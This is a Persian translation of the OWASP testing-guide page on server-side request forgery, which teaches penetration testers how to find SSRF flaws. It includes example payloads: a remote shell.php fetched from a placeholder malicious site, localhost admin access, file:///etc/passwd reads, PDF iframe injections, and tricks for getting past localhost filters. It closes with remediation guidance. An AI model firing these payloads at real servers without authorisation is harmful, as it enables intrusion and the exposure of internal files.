# آزمایش جعل درخواست سمت سرور (SSRF)

*Testing for Server-Side Request Forgery*

|شناسه          |
|------------|
|WSTG-INPV-19|

## خلاصه

برنامه‌های وب اغلب با منابع داخلی یا خارجی تعامل دارند. گرچه ممکن است انتظار داشته باشید فقط منبع موردنظر داده ارسالی شما را مدیریت کند، داده‌ای که درست مدیریت نشده باشد می‌تواند موقعیتی بسازد که حملات تزریق ممکن شود. یکی از این حملات تزریق را جعل درخواست سمت سرور (SSRF) می‌نامند. حمله موفق SSRF می‌تواند به مهاجم دسترسی به اقدامات محدودشده، سرویس‌های داخلی یا فایل‌های داخلی داخل برنامه یا سازمان بدهد. در بعضی موارد حتی می‌تواند به اجرای کد از راه دور (RCE) منجر شود.

## اهداف آزمایش

- نقاط تزریق SSRF را شناسایی کنید.
- آزمایش کنید که آیا نقاط تزریق قابل بهره‌برداری هستند یا خیر.
- شدت آسیب‌پذیری را ارزیابی کنید.

## روش انجام آزمایش

هنگام آزمایش SSRF تلاش می‌کنید سرور هدف را وادار کنید ناخواسته محتوایی بارگذاری یا ذخیره کند که می‌تواند مخرب باشد. رایج‌ترین آزمایش، گنجاندن فایل محلی و راه دور است. جنبه دیگری هم برای SSRF هست: رابطه اعتمادی که اغلب پدید می‌آید و در آن سرور برنامه می‌تواند با سامانه‌های پشتیبان دیگری تعامل کند که کاربران مستقیماً به آن‌ها دسترسی ندارند. این سامانه‌های پشتیبان اغلب نشانی‌های IP خصوصی غیرقابل‌مسیریابی (non-routable) دارند یا به میزبان‌های خاصی محدود شده‌اند. چون توپولوژی شبکه از آن‌ها محافظت می‌کند، اغلب فاقد کنترل‌های پیچیده هستند. این سامانه‌های داخلی اغلب داده یا عملکرد حساس دارند.

درخواست زیر را در نظر بگیرید:

``` http
GET https://example.com/page?page=about.php
```

می‌توانید این درخواست را با payloadهای زیر بیازمایید.

### بارگذاری محتوای یک فایل

```http
GET https://example.com/page?page=https://malicioussite.com/shell.php
```

### دسترسی به یک صفحه محدودشده

```http
GET https://example.com/page?page=http://localhost/admin
```

یا:

```http
GET https://example.com/page?page=http://127.0.0.1/admin
```

از رابط loopback برای دسترسی به محتوایی استفاده کنید که فقط برای خودِ میزبان محدود شده است. این سازوکار یعنی اگر به میزبان دسترسی داشته باشید، سطح دسترسی مستقیم به صفحه `admin` را هم دارید.

این نوع روابط اعتماد ــ جایی که درخواست‌های سرچشمه‌گرفته از ماشین محلی متفاوت از درخواست‌های عادی مدیریت می‌شوند ــ اغلب همان چیزی است که SSRF را به آسیب‌پذیری‌ای بحرانی تبدیل می‌کند.

### واکشی یک فایل محلی

```http
GET https://example.com/page?page=file:///etc/passwd
```

### روش‌های HTTP به‌کاررفته

همه payloadهای بالا برای هر نوع درخواست HTTP قابل استفاده‌اند و می‌توان آن‌ها را در مقادیر هدر و کوکی هم تزریق کرد.

نکته مهم درباره SSRF با درخواست‌های POST این است که SSRF ممکن است به‌صورت کور (blind) هم ظاهر شود، چون برنامه شاید بلافاصله چیزی برنگرداند. در عوض، داده تزریق‌شده ممکن است در عملکردهای دیگری مثل گزارش‌های PDF، رسیدگی به فاکتور یا سفارش و غیره به کار رود؛ که ممکن است توسط کارمندان دیده شود، اما لزوماً برای کاربر نهایی یا آزمایش‌کننده نه.

اطلاعات بیشتر درباره SSRF کور را می‌توانید [اینجا](https://portswigger.net/web-security/ssrf/blind) یا در [بخش منابع](#%D9%85%D9%86%D8%A7%D8%A8%D8%B9) بیابید.

### تولیدکننده‌های PDF

در بعضی موارد، سرور ممکن است فایل‌های بارگذاری‌شده را به فرمت PDF تبدیل کند. تلاش کنید عناصر `<iframe>`، `<img>`، `<base>` یا `<script>` یا توابع CSS ‏`url()` اشاره‌کننده به سرویس‌های داخلی را تزریق کنید.

```html
<iframe src="file:///etc/passwd" width="400" height="400">
<iframe src="file:///c:/windows/win.ini" width="400" height="400">
```

### دور زدن رایج فیلترها

برخی برنامه‌ها ارجاع به `localhost` و `127.0.0.1` را مسدود می‌کنند. این کار را می‌توان با موارد زیر دور زد:

- استفاده از نمایش جایگزین IP که به `127.0.0.1` می‌رسد:
  - نمایش دهدهی: `2130706433`
  - نمایش هشت‌هشتی: `017700000001`
  - کوتاه‌سازی IP: `127.1`
- مبهم‌سازی رشته‌ای (String obfuscation)
- ثبت دامنه‌ای که به `127.0.0.1` ترجمه (resolve) شود

گاهی برنامه ورودی‌ای را می‌پذیرد که با عبارتی خاص، مثل یک دامنه، مطابقت داشته باشد. اگر تجزیه‌کننده ساختار (schema) URL درست پیاده‌سازی نشده باشد، می‌توان آن را دور زد و حملاتی مشابه [حملات معنایی](https://tools.ietf.org/html/rfc3986#section-7.6) انجام داد.

- استفاده از نویسه `@` برای جداسازی بین اطلاعات کاربر (userinfo) و میزبان: `https://expected-domain@attacker-domain`
- تکه‌تکه‌سازی URL با نویسه `#`: `https://attacker-domain#expected-domain`
- کدگذاری URL
- فازینگ
- ترکیب همه موارد بالا

برای payloadها و تکنیک‌های دور زدن اضافی، بخش [منابع](#%D9%85%D9%86%D8%A7%D8%A8%D8%B9) را ببینید.

## اصلاح

مقابله با SSRF بدون استفاده از فهرست‌های مجاز (که تنها IPها و URLهای مشخصی را مجاز می‌دانند) بسیار دشوار است. برای اطلاعات بیشتر درباره پیشگیری از SSRF، [برگه تقلب پیشگیری از جعل درخواست سمت سرور](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html) را بخوانید.

## منابع

- [swisskyrepo: SSRF Payloads](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
- [Reading Internal Files Using SSRF Vulnerability](https://medium.com/@neerajedwards/reading-internal-files-using-ssrf-vulnerability-703c5706eefb)
- [Abusing the AWS Metadata Service Using SSRF Vulnerabilities](https://blog.christophetd.fr/abusing-aws-metadata-service-using-ssrf-vulnerabilities/)
- [OWASP Server Side Request Forgery Prevention Cheatsheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [Portswigger: SSRF](https://portswigger.net/web-security/ssrf)
- [Portswigger: Blind SSRF](https://portswigger.net/web-security/ssrf/blind)
- [Bugcrowd Webinar: SSRF](https://www.bugcrowd.com/resources/webinars/server-side-request-forgery/)
- [Hackerone Blog: SSRF](https://www.hackerone.com/blog-How-To-Server-Side-Request-Forgery-SSRF)
- [Hacker101: SSRF](https://www.hacker101.com/sessions/ssrf.html)
- [URI Generic Syntax](https://tools.ietf.org/html/rfc3986)
